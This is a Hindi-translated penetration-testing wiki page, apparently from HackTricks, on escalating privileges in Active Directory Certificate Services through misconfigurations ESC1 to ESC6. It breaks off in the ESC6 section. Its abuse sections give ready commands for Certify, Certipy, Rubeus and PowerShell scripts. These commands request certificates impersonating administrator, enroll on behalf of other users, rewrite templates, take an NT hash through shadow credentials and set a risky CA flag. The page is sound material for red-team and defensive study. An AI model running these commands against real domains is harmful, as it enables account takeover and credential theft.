# <span class="translation-source-anchor" id="ad-cs-domain-escalation"></span>AD CS डोमेन एस्केलेशन

{{#include ../../../banners/hacktricks-training.md}}


**यह पोस्ट के एस्केलेशन तकनीक वाले अनुभागों का सारांश है:**

- [https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf](https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf)<sup>[[6]](#references)</sup>
- [https://research.ifcr.dk/certipy-4-0-esc9-esc10-bloodhound-gui-new-authentication-and-request-methods-and-more-7237d88061f7](https://research.ifcr.dk/certipy-4-0-esc9-esc10-bloodhound-gui-new-authentication-and-request-methods-and-more-7237d88061f7)<sup>[[7]](#references)</sup>
- [https://github.com/ly4k/Certipy](https://github.com/ly4k/Certipy)

## <span class="translation-source-anchor" id="misconfigured-certificate-templates---esc1"></span>गलत कॉन्फ़िगर किए गए प्रमाणपत्र टेम्पलेट - ESC1

### <span class="translation-source-anchor" id="explanation"></span>व्याख्या

### <span class="translation-source-anchor" id="misconfigured-certificate-templates---esc1-explained"></span>गलत कॉन्फ़िगर किए गए प्रमाणपत्र टेम्पलेट - ESC1 की व्याख्या

- **एंटरप्राइज़ CA कम विशेषाधिकार वाले उपयोगकर्ताओं को नामांकन अधिकार देता है।**
- **प्रबंधक की स्वीकृति आवश्यक नहीं है।**
- **अधिकृत कर्मियों के हस्ताक्षर आवश्यक नहीं हैं।**
- **प्रमाणपत्र टेम्पलेट पर सुरक्षा डिस्क्रिप्टर अत्यधिक अनुमतिशील हैं, जिससे कम विशेषाधिकार वाले उपयोगकर्ताओं को नामांकन अधिकार मिल जाते हैं।**
- **प्रमाणपत्र टेम्पलेट को ऐसे EKU परिभाषित करने के लिए कॉन्फ़िगर किया गया है जो प्रमाणीकरण में सहायक होते हैं:**
  - क्लाइंट प्रमाणीकरण (OID 1.3.6.1.5.5.7.3.2), PKINIT क्लाइंट प्रमाणीकरण (1.3.6.1.5.2.3.4), स्मार्ट कार्ड लॉगऑन (OID 1.3.6.1.4.1.311.20.2.2), कोई भी प्रयोजन (OID 2.5.29.37.0), या कोई EKU नहीं (SubCA) जैसे विस्तारित कुंजी उपयोग (EKU) पहचानकर्ता शामिल हैं।
- **टेम्पलेट अनुरोधकर्ताओं को प्रमाणपत्र हस्ताक्षर अनुरोध (CSR) में subjectAltName शामिल करने की अनुमति देता है:**
  - यदि प्रमाणपत्र में subjectAltName (SAN) मौजूद हो, तो Active Directory (AD) पहचान सत्यापित करने के लिए उसे प्राथमिकता देता है। इसका अर्थ है कि CSR में SAN निर्दिष्ट करके किसी भी उपयोगकर्ता (जैसे, डोमेन एडमिनिस्ट्रेटर) का रूप धारण करने के लिए प्रमाणपत्र का अनुरोध किया जा सकता है। अनुरोधकर्ता SAN निर्दिष्ट कर सकता है या नहीं, यह प्रमाणपत्र टेम्पलेट के AD ऑब्जेक्ट में `mspki-certificate-name-flag` गुण से निर्धारित होता है। यह गुण एक बिटमास्क है, और `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT` फ़्लैग मौजूद होने पर अनुरोधकर्ता SAN निर्दिष्ट कर सकता है।

> [!CAUTION]
> ये सेटिंग ESC1 टेम्पलेट के संभावित उम्मीदवार की पहचान करती हैं, न कि प्रतिरूपण के पूरे हो चुके रास्ते की। जाँचें कि लक्षित प्रिंसिपल उस CA पर नामांकन कर सकता है जो टेम्पलेट प्रकाशित करता है, CA नामांकन की अनुमति है, और जारी किया गया प्रमाणपत्र प्रमाणीकरण एंडपॉइंट के मज़बूत SID मैपिंग नियमों को पूरा करता है। वर्तमान पैच किए गए KDC अनुरोधित UPN को अस्वीकार कर सकते हैं, यदि प्रमाणपत्र का SID लक्ष्य से मेल नहीं खाता; [Microsoft की प्रमाणपत्र मैपिंग संबंधी मार्गदर्शिका](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers) देखें।

**Domain Computers** को दिए गए नामांकन अधिकार, मूल उपयोगकर्ता के नामांकन में असमर्थ होने पर भी, तैयार की गई कंप्यूटर पहचान को पात्र बना सकते हैं। कंप्यूटर प्रिंसिपल के अधिकारों का अलग से आकलन करें। अनुरोध करने से पहले `msPKI-Minimal-Key-Size` जाँचें: 4096-बिट RSA कुंजियों की आवश्यकता वाला टेम्पलेट क्लाइंट की 2048-बिट डिफ़ॉल्ट कुंजी को अस्वीकार करता है। अनुरोध में दिया गया लक्षित SID, SID बेमेल को केवल तभी दूर कर सकता है जब CA और KDC परिणामी प्रमाणपत्र तथा मैपिंग को स्वीकार करें; न तो टेम्पलेट फ़्लैग और न ही अकेला Enroll ACE इसका प्रमाण है।

यह सुविधा कभी-कभी उत्पादों या परिनियोजन सेवाओं द्वारा HTTPS या होस्ट प्रमाणपत्र तुरंत बनाने की सुविधा देने के लिए, या समझ की कमी के कारण सक्षम की जाती है।

यह नोट किया गया है कि इस विकल्प से प्रमाणपत्र बनाने पर चेतावनी दिखाई देती है, जबकि किसी मौजूदा प्रमाणपत्र टेम्पलेट (जैसे `WebServer` टेम्पलेट, जिसमें `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT` सक्षम है) की प्रतिलिपि बनाकर उसमें प्रमाणीकरण OID शामिल करने के लिए संशोधित करने पर ऐसा नहीं होता।<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="abuse"></span>दुरुपयोग

**कमज़ोर प्रमाणपत्र टेम्पलेट ढूँढ़ने** के लिए यह चला सकते हैं:

```bash
Certify.exe find /vulnerable
certipy find -username john@corp.local -password Passw0rd -dc-ip 172.16.126.128
```

**किसी व्यवस्थापक का रूप धारण करने के लिए इस कमज़ोरी का दुरुपयोग** करने हेतु यह चलाया जा सकता है:

```bash
# Impersonate by setting SAN to a target principal (UPN or sAMAccountName)
Certify.exe request /ca:dc.domain.local-DC-CA /template:VulnTemplate /altname:administrator@corp.local

# Optionally pin the target's SID into the request (post-2022 SID mapping aware)
Certify.exe request /ca:dc.domain.local-DC-CA /template:VulnTemplate /altname:administrator /sid:S-1-5-21-1111111111-2222222222-3333333333-500

# Some CAs accept an otherName/URL SAN attribute carrying the SID value as well
Certify.exe request /ca:dc.domain.local-DC-CA /template:VulnTemplate /altname:administrator \
  /url:tag:microsoft.com,2022-09-14:sid:S-1-5-21-1111111111-2222222222-3333333333-500

# Certipy equivalent
certipy req -username john@corp.local -password Passw0rd! -target-ip ca.corp.local -ca 'corp-CA' \
  -template 'ESC1' -upn 'administrator@corp.local'
```

फिर जनरेट किए गए **प्रमाणपत्र को `.pfx`** फ़ॉर्मैट में बदलकर, **Rubeus या certipy का उपयोग करके फिर से प्रमाणीकरण** के लिए इस्तेमाल किया जा सकता है:<sup>[[5]](#references)</sup>

```bash
Rubeus.exe asktgt /user:localdomain /certificate:localadmin.pfx /password:password123! /ptt
certipy auth -pfx 'administrator.pfx' -username 'administrator' -domain 'corp.local' -dc-ip 172.16.19.100
```

PFX जनरेट करने के लिए Windows बाइनरी "Certreq.exe" और "Certutil.exe" का उपयोग किया जा सकता है: https://gist.github.com/b4cktr4ck2/95a9b908e57460d9958e8238f85ef8ee

AD फ़ॉरेस्ट के कॉन्फ़िगरेशन स्कीमा में प्रमाणपत्र टेम्पलेट की गणना—विशेष रूप से ऐसे टेम्पलेट जिनमें अनुमोदन या हस्ताक्षर आवश्यक नहीं हैं और जिनमें Client Authentication या Smart Card Logon EKU है, और जिनमें `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT` फ़्लैग सक्षम है—निम्नलिखित LDAP क्वेरी चलाकर की जा सकती है:

```
(&(objectclass=pkicertificatetemplate)(!(mspki-enrollmentflag:1.2.840.113556.1.4.804:=2))(|(mspki-ra-signature=0)(!(mspki-rasignature=*)))(|(pkiextendedkeyusage=1.3.6.1.4.1.311.20.2.2)(pkiextendedkeyusage=1.3.6.1.5.5.7.3.2)(pkiextendedkeyusage=1.3.6.1.5.2.3.4)(pkiextendedkeyusage=2.5.29.37.0)(!(pkiextendedkeyusage=*)))(mspkicertificate-name-flag:1.2.840.113556.1.4.804:=1))
```

## <span class="translation-source-anchor" id="misconfigured-certificate-templates---esc2"></span>गलत तरीके से कॉन्फ़िगर किए गए प्रमाणपत्र टेम्पलेट - ESC2

### <span class="translation-source-anchor" id="explanation-1"></span>व्याख्या

दूसरा दुरुपयोग परिदृश्य पहले का ही एक रूपांतर है:

1. एंटरप्राइज़ CA कम विशेषाधिकार वाले उपयोगकर्ताओं को नामांकन अधिकार देता है।
2. प्रबंधक के अनुमोदन की आवश्यकता अक्षम है।
3. अधिकृत हस्ताक्षरों की आवश्यकता शामिल नहीं है।
4. प्रमाणपत्र टेम्पलेट पर अत्यधिक अनुमतिशील सुरक्षा डिस्क्रिप्टर कम विशेषाधिकार वाले उपयोगकर्ताओं को प्रमाणपत्र नामांकन अधिकार देता है।
5. **प्रमाणपत्र टेम्पलेट में Any Purpose EKU या कोई EKU न होना निर्धारित है।**

**Any Purpose EKU** हमलावर को **किसी भी उद्देश्य** के लिए प्रमाणपत्र प्राप्त करने की अनुमति देता है, जिसमें क्लाइंट प्रमाणीकरण, सर्वर प्रमाणीकरण, कोड साइनिंग आदि शामिल हैं। इस परिदृश्य का शोषण करने के लिए **ESC3 में इस्तेमाल की गई तकनीक** अपनाई जा सकती है।

**कोई EKU नहीं** वाले प्रमाणपत्र, जो अधीनस्थ CA प्रमाणपत्रों की तरह काम करते हैं, का **किसी भी उद्देश्य** के लिए दुरुपयोग किया जा सकता है और उनका **नए प्रमाणपत्रों पर हस्ताक्षर करने के लिए भी उपयोग किया जा सकता है**। इसलिए, हमलावर अधीनस्थ CA प्रमाणपत्र का उपयोग करके नए प्रमाणपत्रों में मनमाने EKU या फ़ील्ड निर्दिष्ट कर सकता है।

हालाँकि, **डोमेन प्रमाणीकरण** के लिए बनाए गए नए प्रमाणपत्र काम नहीं करेंगे, यदि अधीनस्थ CA पर **`NTAuthCertificates`** ऑब्जेक्ट द्वारा भरोसा न किया गया हो, जो कि डिफ़ॉल्ट सेटिंग है। फिर भी, हमलावर किसी भी EKU और मनमाने प्रमाणपत्र मानों वाले **नए प्रमाणपत्र** बना सकता है। इनका संभावित रूप से कई तरह के उद्देश्यों (जैसे, कोड साइनिंग, सर्वर प्रमाणीकरण आदि) के लिए **दुरुपयोग** किया जा सकता है और नेटवर्क के अन्य ऐप्लिकेशन, जैसे SAML, AD FS या IPSec, पर इनके गंभीर प्रभाव पड़ सकते हैं।<sup>[[6]](#references)</sup>

AD फ़ॉरेस्ट के कॉन्फ़िगरेशन स्कीमा में इस परिदृश्य से मेल खाने वाले टेम्पलेट की गणना के लिए निम्नलिखित LDAP क्वेरी चलाई जा सकती है:

```
(&(objectclass=pkicertificatetemplate)(!(mspki-enrollmentflag:1.2.840.113556.1.4.804:=2))(|(mspki-ra-signature=0)(!(mspki-rasignature=*)))(|(pkiextendedkeyusage=2.5.29.37.0)(!(pkiextendedkeyusage=*))))
```

## <span class="translation-source-anchor" id="misconfigured-enrolment-agent-templates---esc3"></span>गलत तरीके से कॉन्फ़िगर किए गए नामांकन एजेंट टेम्पलेट - ESC3

### <span class="translation-source-anchor" id="explanation-2"></span>व्याख्या

यह परिदृश्य पहले और दूसरे जैसा है, लेकिन इसमें **दुरुपयोग** एक **अलग EKU** (Certificate Request Agent) का होता है और **2 अलग-अलग टेम्पलेट** होते हैं (इसलिए इसमें आवश्यकताओं के 2 सेट होते हैं),

**Certificate Request Agent EKU** (OID 1.3.6.1.4.1.311.20.2.1), जिसे Microsoft के दस्तावेज़ों में **Enrollment Agent** कहा जाता है, किसी प्रिंसिपल को **किसी अन्य उपयोगकर्ता की ओर से** **प्रमाणपत्र** के लिए **नामांकन** करने की अनुमति देता है।

**“enrollment agent”** ऐसे **टेम्पलेट** में नामांकन करता है और प्राप्त **प्रमाणपत्र का उपयोग दूसरे उपयोगकर्ता की ओर से CSR पर सह-हस्ताक्षर करने के लिए करता है**। इसके बाद वह **भेजता** है **सह-हस्ताक्षरित CSR** को CA के पास, ऐसे **टेम्पलेट** में नामांकन करते हुए जो **“किसी अन्य की ओर से नामांकन” की अनुमति देता है**, और CA **“दूसरे” उपयोगकर्ता का प्रमाणपत्र जारी करता है**।<sup>[[6]](#references)</sup>

**आवश्यकताएँ 1:**

- Enterprise CA कम विशेषाधिकार वाले उपयोगकर्ताओं को नामांकन के अधिकार देता है।
- प्रबंधक की मंज़ूरी की आवश्यकता हटा दी गई है।
- अधिकृत हस्ताक्षरों की कोई आवश्यकता नहीं है।
- प्रमाणपत्र टेम्पलेट का सुरक्षा डिस्क्रिप्टर अत्यधिक अनुमतिशील है और कम विशेषाधिकार वाले उपयोगकर्ताओं को नामांकन के अधिकार देता है।
- प्रमाणपत्र टेम्पलेट में Certificate Request Agent EKU शामिल है, जिससे अन्य प्रिंसिपलों की ओर से दूसरे प्रमाणपत्र टेम्पलेटों के लिए अनुरोध किया जा सकता है।

**आवश्यकताएँ 2:**

- Enterprise CA कम विशेषाधिकार वाले उपयोगकर्ताओं को नामांकन के अधिकार देता है।
- प्रबंधक की मंज़ूरी को दरकिनार किया जाता है।
- संस्करण 1 का लक्ष्य टेम्पलेट, नामांकन एजेंट को नए सूक्ष्म-स्तरीय जारीकरण-नीति नियंत्रणों के बिना स्वीकार कर सकता है; संस्करण 2 या नए संस्करण के लिए, केवल संस्करण के आधार पर टेम्पलेट को बाहर करने के बजाय, उसकी एप्लिकेशन-पॉलिसी जारीकरण आवश्यकताओं और अधिकृत हस्ताक्षरों का मूल्यांकन करें।
- प्रमाणपत्र टेम्पलेट में परिभाषित EKU डोमेन प्रमाणीकरण की अनुमति देता है।
- CA पर नामांकन एजेंटों के लिए प्रतिबंध लागू नहीं किए गए हैं।

लक्ष्य टेम्पलेट को चुने गए CA द्वारा प्रकाशित भी होना चाहिए, लक्ष्य खाते को नामांकन की अनुमति देनी चाहिए और इच्छित डोमेन-प्रमाणीकरण उपयोग का समर्थन करना चाहिए। उस खाते पर आवश्यक subject/SAN विशेषताओं की जाँच करें; उदाहरण के लिए, AD से subject ईमेल बनाने वाला टेम्पलेट, आवश्यक `mail` मान के बिना किसी खाते के लिए प्रमाणपत्र जारी नहीं कर सकता। केवल एजेंट प्रमाणपत्र से लक्ष्य टेम्पलेट की ये शर्तें पूरी नहीं होतीं।

### <span class="translation-source-anchor" id="abuse-1"></span>दुरुपयोग

इस परिदृश्य का दुरुपयोग करने के लिए आप [**Certify**](https://github.com/GhostPack/Certify) या [**Certipy**](https://github.com/ly4k/Certipy) का उपयोग कर सकते हैं:<sup>[[4]](#references)</sup>

```bash
# Request an enrollment agent certificate
Certify.exe request /ca:DC01.DOMAIN.LOCAL\DOMAIN-CA /template:Vuln-EnrollmentAgent
certipy req -username john@corp.local -password Passw0rd! -target-ip ca.corp.local' -ca 'corp-CA' -template 'templateName'

# Enrollment agent certificate to issue a certificate request on behalf of
# another user to a template that allow for domain authentication
Certify.exe request /ca:DC01.DOMAIN.LOCAL\DOMAIN-CA /template:User /onbehalfof:CORP\itadmin /enrollment:enrollmentcert.pfx /enrollcertpwd:asdf
certipy req -username john@corp.local -password Pass0rd! -target-ip ca.corp.local -ca 'corp-CA' -template 'User' -on-behalf-of 'corp\administrator' -pfx 'john.pfx'

# Use Rubeus with the certificate to authenticate as the other user
Rubeu.exe asktgt /user:CORP\itadmin /certificate:itadminenrollment.pfx /password:asdf
```

Enterprise CA यह सीमित कर सकते हैं कि किन **उपयोगकर्ताओं** को **enrollment agent प्रमाणपत्र** **प्राप्त** करने की अनुमति है, किन टेम्पलेटों में नामांकन **एजेंटों** को नामांकन की अनुमति है, और किन **खातों** की ओर से enrollment agent कार्य कर सकता है। यह `certsrc.msc` **स्नैप-इन** खोलकर, **CA पर राइट-क्लिक करके**, **Properties पर क्लिक करके**, और फिर “Enrollment Agents” टैब पर **जाकर** किया जाता है।

हालाँकि, यह बताया गया है कि प्रमाणन प्राधिकरणों (CAs) की **डिफ़ॉल्ट** सेटिंग “**नामांकन एजेंटों पर प्रतिबंध न लगाएँ**” है। जब प्रशासक नामांकन एजेंटों पर प्रतिबंध सक्षम करते हैं और सेटिंग को “नामांकन एजेंटों पर प्रतिबंध लगाएँ” पर रखते हैं, तब भी डिफ़ॉल्ट कॉन्फ़िगरेशन बेहद अनुमति-प्रधान रहता है। यह **Everyone** को किसी के भी रूप में सभी टेम्पलेट में नामांकन करने की पहुँच देता है।

### <span class="translation-source-anchor" id="windows-only-powershell-pocs-with-certi-bhai"></span>Certi-Bhai के साथ केवल-Windows PowerShell PoCs

[**Certi-Bhai**](https://github.com/incredibleindishell/Certi-Bhai), Certify या Certipy के बिना ESC1 और ESC2/ESC3 का अभ्यास कराता है। इसकी स्क्रिप्टें `X509Enrollment` COM API से निर्यात-योग्य 2048-बिट RSA कुंजी बनाती हैं, PKCS#10 अनुरोध तैयार करती हैं, LDAP के ज़रिए पहला `pKIEnrollmentService` खोजती हैं, उसे `CertificateAuthority.Request` के ज़रिए सबमिट करती हैं, प्रतिक्रिया को `Cert:\CurrentUser\My` में इंस्टॉल करती हैं, और Base64-एन्कोडेड PFX निर्यात करती हैं। ESC1 स्क्रिप्ट हमलावर द्वारा चुना गया UPN SAN जोड़ती है (`XCN_CERT_ALT_NAME_USER_PRINCIPLE_NAME`, मान `0xb`), जबकि ESC2/ESC3 स्क्रिप्टें पहली प्रमाणपत्र का उपयोग करके किसी अन्य की ओर से PKCS#7 अनुरोध पर हस्ताक्षर करती हैं।<sup>[[27]](#references)</sup>

```powershell
# ESC1: supply the identity in the subject and UPN SAN
.\ESC1\esc1.ps1 -subjectName "CN=Administrator,CN=Users,DC=corp,DC=local" `
  -altName "administrator@corp.local" -templateName "VulnESC1" -pfxPass "PfxPass!"

# ESC2/ESC3: obtain an agent-capable certificate, then enroll for the target
.\ESC3\esc3_working.ps1 -templateName "VulnEnrollmentAgent" `
  -target_user "administrator" -domain "CORP" -pfxPass "PfxPass!"
```

स्क्रिप्टें **PFX** का Base64 प्रिंट करती हैं, जिसमें निजी कुंजी शामिल होती है, ताकि इसे सीधे Rubeus के साथ इस्तेमाल किया जा सके। इसे `[Convert]::ToBase64String($cert.RawData)` से न बदलें: `RawData` केवल सार्वजनिक प्रमाणपत्र को एन्कोड करता है और PKINIT अनुरोध पर हस्ताक्षर नहीं कर सकता।<sup>[[5]](#references)[[27]](#references)</sup>

```powershell
Rubeus.exe asktgt /user:administrator /certificate:<BASE64_PFX> /password:PfxPass! /nowrap
```

## <span class="translation-source-anchor" id="vulnerable-certificate-template-access-control---esc4"></span>कमज़ोर प्रमाणपत्र टेम्पलेट एक्सेस कंट्रोल - ESC4

### <span class="translation-source-anchor" id="explanation-3"></span>**व्याख्या**

**सुरक्षा डिस्क्रिप्टर** यह परिभाषित करता है कि **प्रमाणपत्र टेम्पलेट** के संबंध में विशिष्ट **AD प्रिंसिपल** के पास कौन-सी **अनुमतियाँ** हैं।

यदि किसी **हमलावर** के पास किसी **टेम्पलेट** को **बदलने** और कोई **शोषण-योग्य गलत कॉन्फ़िगरेशन** **लागू** करने के लिए आवश्यक **अनुमतियाँ** हों, जिनका उल्लेख **पिछले अनुभागों** में बताया गया है, तो विशेषाधिकार बढ़ाना संभव हो सकता है।

प्रमाणपत्र टेम्पलेट पर लागू होने वाली उल्लेखनीय अनुमतियाँ ये हैं:<sup>[[6]](#references)</sup>

- **Owner:** ऑब्जेक्ट पर अंतर्निहित नियंत्रण देता है, जिससे किसी भी विशेषता को संशोधित किया जा सकता है।
- **FullControl:** ऑब्जेक्ट पर पूर्ण अधिकार देता है, जिसमें किसी भी विशेषता को बदलने की क्षमता भी शामिल है।
- **WriteOwner:** ऑब्जेक्ट के स्वामी को हमलावर के नियंत्रण वाले प्रिंसिपल में बदलने की अनुमति देता है।
- **WriteDacl:** पहुँच नियंत्रणों में बदलाव की अनुमति देता है, जिससे हमलावर को FullControl मिल सकता है।
- **WriteProperty:** ऑब्जेक्ट की किसी भी प्रॉपर्टी को संपादित करने की अनुमति देता है।

`CN=Certificate Templates,CN=Public Key Services,CN=Services,...` कंटेनर पर DACL की भी समीक्षा करें। लागू `CreateChild` ACE, जो [`pKICertificateTemplate` क्लास](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adsc/db4b45f7-e57a-4ae1-9b8f-1b107b69d98c) तक सीमित हो, या व्यापक पूर्ण नियंत्रण, नया टेम्पलेट ऑब्जेक्ट बनाने के लिए एक संभावित अनुमति है। [Microsoft के दस्तावेज़ों](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-wcce/9279abb2-3dfa-4631-845c-43c187ac4b44) के अनुसार, कंटेनर में ये टेम्पलेट ऑब्जेक्ट होते हैं। निर्णय लेने से पहले मिलते-जुलते deny ACE और inheritance की समीक्षा करें कि ऑब्जेक्ट बनाना वास्तव में प्रभावी होगा या नहीं। बनाया गया टेम्पलेट अपने-आप प्रमाणपत्र जारी नहीं करता: CA को उसे प्रकाशित करना होगा, अनुरोध करने वाले प्रिंसिपल के पास नामांकन की अनुमति होनी चाहिए, और प्रमाणपत्र को प्रमाणीकरण एंडपॉइंट पर इच्छित पहचान से मैप होना चाहिए।

### <span class="translation-source-anchor" id="abuse-2"></span>दुरुपयोग

टेम्पलेट और अन्य PKI ऑब्जेक्ट पर संपादन अधिकार रखने वाले प्रिंसिपलों की पहचान करने के लिए, Certify से गणना करें:

```bash
Certify.exe find /showAllPermissions
Certify.exe pkiobjects /domain:corp.local /showAdmins
```

पिछले उदाहरण जैसा प्रिविलेज एस्केलेशन:

<figure><img src="../../../images/image (814).png" alt=""><figcaption></figcaption></figure>

ESC4 वह स्थिति है जब किसी उपयोगकर्ता के पास प्रमाणपत्र टेम्पलेट पर लिखने के विशेषाधिकार होते हैं। उदाहरण के लिए, इसका दुरुपयोग करके प्रमाणपत्र टेम्पलेट का कॉन्फ़िगरेशन ओवरराइट किया जा सकता है, जिससे टेम्पलेट ESC1 के प्रति असुरक्षित हो जाता है।

ऐसा टेम्पलेट जो पहले से नामांकनकर्ता को विषय देने देता है, लेकिन जिसका उपयोग केवल Server Authentication के लिए है, अपने-आप में उपयोगकर्ता-लॉगऑन टेम्पलेट नहीं होता। टेम्पलेट पर प्रभावी नियंत्रण अधिकार होने पर, हमलावर प्रमाणपत्र का अनुरोध करने से पहले उसके प्रमाणीकरण EKU या एप्लिकेशन नीतियाँ बदल सकता है; [Microsoft, Smartcard Logon EKU के साइन-इन उद्देश्य का दस्तावेज़ीकरण करता है](https://learn.microsoft.com/en-us/windows-server/identity/ad-cs/certificate-template-concepts). पुष्टि करें कि CA संशोधित टेम्पलेट प्रकाशित करता है, अनुरोधकर्ता नामांकन कर सकता है, अनुमोदन/हस्ताक्षर की आवश्यकताएँ पूरी होती हैं, और जारी किया गया प्रमाणपत्र इच्छित खाते से मैप होता है। विशेष रूप से, [Full Enforcement में पैच किए गए डोमेन कंट्रोलर](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers) मज़बूत मैपिंग के बिना प्रमाणपत्र अस्वीकार करते हैं; अनुरोध में लक्ष्य UPN जोड़ने से यह आवश्यकता दरकिनार नहीं होती।

जैसा कि ऊपर दिए गए पथ में देखा जा सकता है, केवल `JOHNPC` के पास ये विशेषाधिकार हैं, लेकिन हमारे उपयोगकर्ता `JOHN` के पास अब `JOHNPC` से जुड़ा नया `AddKeyCredentialLink` एज है। चूँकि यह तकनीक प्रमाणपत्रों से संबंधित है, इसलिए मैंने इस हमले को भी लागू किया है, जिसे [Shadow Credentials](https://posts.specterops.io/shadow-credentials-abusing-key-trust-account-mapping-for-takeover-8ee1a53566ab) कहा जाता है।<sup>[[8]](#references)</sup> यहाँ पीड़ित का NT हैश प्राप्त करने के लिए Certipy के `shadow auto` कमांड की एक छोटी-सी झलक है।

```bash
certipy shadow auto 'corp.local/john:Passw0rd!@dc.corp.local' -account 'johnpc'
```

**Certipy** एक ही कमांड से प्रमाणपत्र टेम्पलेट का कॉन्फ़िगरेशन ओवरराइट कर सकता है। **डिफ़ॉल्ट रूप से**, Certipy कॉन्फ़िगरेशन को **ओवरराइट** करके उसे **ESC1 के प्रति असुरक्षित** बना देगा। हम पुराने कॉन्फ़िगरेशन को सहेजने के लिए **`-save-old` पैरामीटर भी निर्दिष्ट कर सकते हैं**, जो हमारे हमले के बाद कॉन्फ़िगरेशन **बहाल** करने में उपयोगी होगा।

```bash
# Make template vuln to ESC1
certipy template -username john@corp.local -password Passw0rd -template ESC4-Test -save-old

# Exploit ESC1
certipy req -username john@corp.local -password Passw0rd -ca corp-DC-CA -target ca.corp.local -template ESC4-Test -upn administrator@corp.local

# Restore config
certipy template -username john@corp.local -password Passw0rd -template ESC4-Test -configuration ESC4-Test.json
```

## <span class="translation-source-anchor" id="vulnerable-pki-object-access-control---esc5"></span>असुरक्षित PKI ऑब्जेक्ट एक्सेस कंट्रोल - ESC5

### <span class="translation-source-anchor" id="explanation-4"></span>व्याख्या

आपस में जुड़े ACL-आधारित संबंधों का व्यापक जाल—जिसमें प्रमाणपत्र टेम्पलेट और सर्टिफ़िकेट अथॉरिटी से परे कई ऑब्जेक्ट शामिल हैं—पूरे AD CS सिस्टम की सुरक्षा को प्रभावित कर सकता है। सुरक्षा पर महत्वपूर्ण प्रभाव डाल सकने वाले इन ऑब्जेक्ट में शामिल हैं:

- CA सर्वर का AD कंप्यूटर ऑब्जेक्ट, जिसे S4U2Self या S4U2Proxy जैसे तरीकों से भंग किया जा सकता है।
- CA सर्वर का RPC/DCOM सर्वर।
- विशिष्ट कंटेनर पथ `CN=Public Key Services,CN=Services,CN=Configuration,DC=<DOMAIN>,DC=<COM>` के भीतर कोई भी अधीनस्थ AD ऑब्जेक्ट या कंटेनर। इस पथ में Certificate Templates कंटेनर, Certification Authorities कंटेनर, NTAuthCertificates ऑब्जेक्ट और Enrollment Services Container जैसे कंटेनर और ऑब्जेक्ट शामिल हैं, लेकिन यह इन्हीं तक सीमित नहीं है।

यदि कम विशेषाधिकार वाला कोई हमलावर इन महत्वपूर्ण घटकों में से किसी पर भी नियंत्रण हासिल कर लेता है, तो PKI सिस्टम की सुरक्षा से समझौता किया जा सकता है।<sup>[[6]](#references)</sup>

## EDITF_ATTRIBUTESUBJECTALTNAME2 - ESC6

### <span class="translation-source-anchor" id="explanation-5"></span>व्याख्या

[**CQure Academy की पोस्ट**](https://cqureacademy.com/blog/enhanced-key-usage) में चर्चा किया गया विषय Microsoft द्वारा बताए गए **`EDITF_ATTRIBUTESUBJECTALTNAME2`** फ़्लैग के निहितार्थों पर भी प्रकाश डालता है। Certification Authority (CA) पर सक्रिय होने पर, यह कॉन्फ़िगरेशन Active Directory® से बनाए गए अनुरोधों सहित **किसी भी अनुरोध** के **सब्जेक्ट अल्टरनेटिव नेम** में **उपयोगकर्ता द्वारा निर्धारित मान** शामिल करने की अनुमति देता है। नतीजतन, यह सुविधा किसी **घुसपैठिए** को डोमेन **प्रमाणीकरण** के लिए कॉन्फ़िगर किए गए **किसी भी टेम्पलेट** के माध्यम से प्रमाणपत्र प्राप्त करने देती है—विशेष रूप से ऐसे टेम्पलेट जिनमें **कम विशेषाधिकार वाले** उपयोगकर्ता प्रमाणपत्र प्राप्त कर सकते हैं, जैसे कि मानक User टेम्पलेट। इसके परिणामस्वरूप, ऐसा प्रमाणपत्र प्राप्त किया जा सकता है जो घुसपैठिए को डोमेन व्यवस्थापक या डोमेन के भीतर **किसी अन्य सक्रिय इकाई** के रूप में प्रमाणित होने में सक्षम बनाता है।<sup>[[9]](#references)</sup>

**नोट**: Certificate Signing Request (CSR) में **अल्टरनेटिव नेम** जोड़ने का तरीका—`certreq.exe` में `-attrib "SAN:"` आर्ग्युमेंट के ज़रिए (जिसे “Name Value Pairs” कहा जाता है)—ESC1 में SAN के शोषण की रणनीति से **अलग** है। यहाँ अंतर इस बात में है कि **खाते की जानकारी किस तरह समाहित की जाती है**—एक एक्सटेंशन के बजाय प्रमाणपत्र एट्रिब्यूट में।

### <span class="translation-source-anchor" id="abuse-3"></span>दुरुपयोग

यह जाँचने के लिए कि सेटिंग सक्रिय है या नहीं, संगठन `certutil.exe` के साथ निम्न कमांड चला सकते हैं:

```bash
certutil -config "CA_HOST\CA_NAME" -getreg "policy\EditFlags"
```

यह कार्रवाई मूलतः **रिमोट रजिस्ट्री एक्सेस** का उपयोग करती है, इसलिए एक वैकल्पिक तरीका यह हो सकता है:

```bash
reg.exe query \\<CA_SERVER>\HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\CertSvc\Configuration\<CA_NAME>\PolicyModules\CertificateAuthority_MicrosoftDefault.Policy\ /v EditFlags
```

[**Certify**](https://github.com/GhostPack/Certify) और [**Certipy**](https://github.com/ly4k/Certipy) जैसे टूल इस गलत कॉन्फ़िगरेशन का पता लगा सकते हैं और इसका शोषण कर सकते हैं:<sup>[[4]](#references)</sup>

```bash
# Detect vulnerabilities, including this one
Certify.exe find

# Exploit vulnerability
Certify.exe request /ca:dc.domain.local\theshire-DC-CA /template:User /altname:localadmin
certipy req -username john@corp.local -password Passw0rd -ca corp-DC-CA -target ca.corp.local -template User -upn administrator@corp.local
```

इन सेटिंग्स को बदलने के लिए, यदि आपके पास **डोमेन व्यवस्थापक** अधिकार या उनके समकक्ष अधिकार हैं, तो किसी भी वर्कस्टेशन से निम्न कमांड चलाया जा सकता है:

```bash
certutil -config "CA_HOST\CA_NAME" -setreg policy\EditFlags +EDITF_ATTRIBUTESUBJECTALTNAME2
```

अपने वातावरण में इस कॉन्फ़िगरेशन को निष्क्रिय करने के लिए, फ़्लैग को इस कमांड से हटाया जा सकता है:

